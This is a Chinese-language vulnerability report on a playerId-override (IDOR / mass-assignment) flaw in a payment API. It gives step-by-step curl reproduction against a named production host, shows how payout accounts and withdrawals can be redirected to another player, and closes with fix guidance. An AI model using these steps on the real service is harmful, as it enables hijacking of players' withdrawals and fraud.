## 原理

服务端（dist/main.js）在三个支付入口把会话身份与请求体做对象展开：

```js
// @1729835
requestDeposit({ playerId, ...dto })
// @1730147
requestWithdrawal({ playerId, ...dto })
// @1730888
submitPayoutAccount({ playerId, ...dto })
// @1729707
depositAccountFor({ playerId, ...query })
```

`playerId` 来自 JWT 会话，但放在展开对象之前 ⇒ body 里若自带 `playerId` 会覆盖会话值。
BindPayoutAccountDto / RequestDepositDto / RequestWithdrawalDto 均**未声明** `playerId` 字段，而全局管道是
`new ValidationPipe({ transform: true })`（@1959，**没有 whitelist / forbidNonWhitelisted**），所以未知字段不被剥离，直接进入 dto。

结论：任一自建玩家的 JWT + 受害者 player UUID ⇒ 以受害者名义提交收款账户 / 充值单 / 提现单。

## 前置

- 目标 API 可达，`Host: nn88-prod-api.<brand>.club`（实测 13.140.64.112:443）
- 自建号：`POST /auth/register` 只要 email+password，返回 201，无邮箱验证、无验证码
- `POST /auth/login` 带 `device:{key:<32 字节 base64url>, platform:"web"}` 换 player JWT
- 已知受害者 player UUID（不需要其口令/会话）
- 受害者名下尚无 VERIFIED/PENDING 收款账户（有则 5027/5028 锁定；REJECTED 可被覆盖）
- 执行机有系统代理时加 `--noproxy '*'`

## 复现

```bash
API=https://nn88-prod-api.88niuniu.club
C='Content-Type: application/json'

# 0) 两个自助注册账号（密码换成自己的测试口令）
curl -s --noproxy '*' -X POST "$API/auth/register" -H "$C" \
  -d '{"email":"t-a@example.com","password":"<REDACTED>"}'
curl -s --noproxy '*' -X POST "$API/auth/register" -H "$C" \
  -d '{"email":"t-b@example.com","password":"<REDACTED>"}'

# 1) 登录取 token（device.key 32 字节 base64url）
curl -s --noproxy '*' -X POST "$API/auth/login" -H "$C" \
  -d '{"email":"t-a@example.com","password":"<REDACTED>","device":{"key":"<32B_B64URL>","platform":"web"}}'
curl -s --noproxy '*' -X POST "$API/auth/login" -H "$C" \
  -d '{"email":"t-b@example.com","password":"<REDACTED>","device":{"key":"<32B_B64URL>","platform":"web"}}'
# 记录 A_TOKEN / B_TOKEN；JWT payload 里 id 即各自 playerId（记作 A_ID / B_ID）

# 2) 基线：两侧都没有收款账户
curl -s --noproxy '*' "$API/payment/payout-account" -H "Authorization: Bearer $A_TOKEN"
curl -s --noproxy '*' "$API/payment/payout-account" -H "Authorization: Bearer $B_TOKEN"
# 期望均为 {"success":true,"data":null}

# 3) 用 A 的会话把收款账户写到 B 名下
curl -s --noproxy '*' -X POST "$API/payment/payout-account" -H "$C" \
  -H "Authorization: Bearer $A_TOKEN" \
  -d '{"bankCode":"MBBEMYKL","accountName":"TEST INJECT B","accountNumber":"5777000011","playerId":"'$B_ID'"}'
# 201 {"success":true,"data":{...,"accountName":"TEST INJECT B","status":"PENDING"}}

# 4) 回读：B 读到自己名下这条，A 仍为 null
curl -s --noproxy '*' "$API/payment/payout-account" -H "Authorization: Bearer $B_TOKEN"   # 200 该对象
curl -s --noproxy '*' "$API/payment/payout-account" -H "Authorization: Bearer $A_TOKEN"   # 200 data:null

# 5) 用 A 的会话在 B 名下造充值单
curl -s --noproxy '*' -X POST "$API/payment/deposits" -H "$C" \
  -H "Authorization: Bearer $A_TOKEN" \
  -d '{"channelId":"<CHANNEL_UUID>","amount":"100.00","receiptUrl":"https://example.com/x.png","reference":"TESTREF","requestId":"<UUID>","playerId":"'$B_ID'"}'
# 201 {"data":{"id":"...","amount":"100.00","status":"PENDING"}}
curl -s --noproxy '*' "$API/payment/deposits" -H "Authorization: Bearer $B_TOKEN"  # totalResults 比基线 +1
curl -s --noproxy '*' "$API/payment/deposits" -H "Authorization: Bearer $A_TOKEN"  # 不变

# 6) 提现链路按注入 playerId 取人
curl -s --noproxy '*' -X POST "$API/payment/withdrawals" -H "$C" \
  -H "Authorization: Bearer $A_TOKEN" \
  -d '{"channelId":"<CHANNEL_UUID>","amount":"100.00","requestId":"<UUID>","playerId":"'$B_ID'"}'
# 409 {"message":"[5026] Your account is waiting for customer service to verify it","error":"PAYOUT_ACCOUNT_PENDING"}  ← B 的账户状态
# 对照：playerId 换成随机 UUID → 403 {"message":"[5006] Player is not active"}
#   ⇒ 服务端确按 body 的 playerId 取人，而非会话身份

# 7) 特权字段不被透传（只有 playerId 走 spread）
curl -s --noproxy '*' -X POST "$API/payment/payout-account" -H "$C" \
  -H "Authorization: Bearer $A_TOKEN" \
  -d '{"bankCode":"MBBEMYKL","accountName":"TEST OWN A","accountNumber":"5777000022","status":"VERIFIED","reviewedAt":"2026-01-01T00:00:00.000Z"}'
# 201 status:"PENDING"、reviewedAt 仍为 null
```

## 判据

1. 注入 `playerId` 后写操作返回 201，且**受害者会话读到了该对象**、攻击者会话读不到 ⇒ 写键由 body 控制（跨玩家 IDOR + 批量赋值合并）。
2. 换成随机 UUID 后业务错误变 `[5006] Player is not active` 而不是走会话身份报错 ⇒ 服务端确实用了注入值。
3. 注入 `status`/`reviewedAt`/`tenantId` 无效、只有 `playerId` 生效 ⇒ 攻击面被限定为“身份替换”，可据此升级评估（提现劫持/代下单）而不必怀疑全字段污染。

## 影响

- 代改他人收款账户：受害者的提现将打到攻击者账户（提现劫持）。受害者的账户一旦被改成 PENDING，其正常提现会被 5026 卡住，形成业务阻断。
- 代建充值单：污染他人账务流水/审核队列，可伪造入金凭证（receiptUrl）骗过人工审核。
- 代发提现：以他人名义提交提现申请，配合 3 中代改的账户完成资金外流路径。

## 修复方向

DTO 显式拒绝 `playerId`（`@IsEmpty()` 或移除），并把管道改为 `new ValidationPipe({whitelist:true, forbidNonWhitelisted:true})`；playerId 只从 JWT 取，不允许从 body/query 覆盖。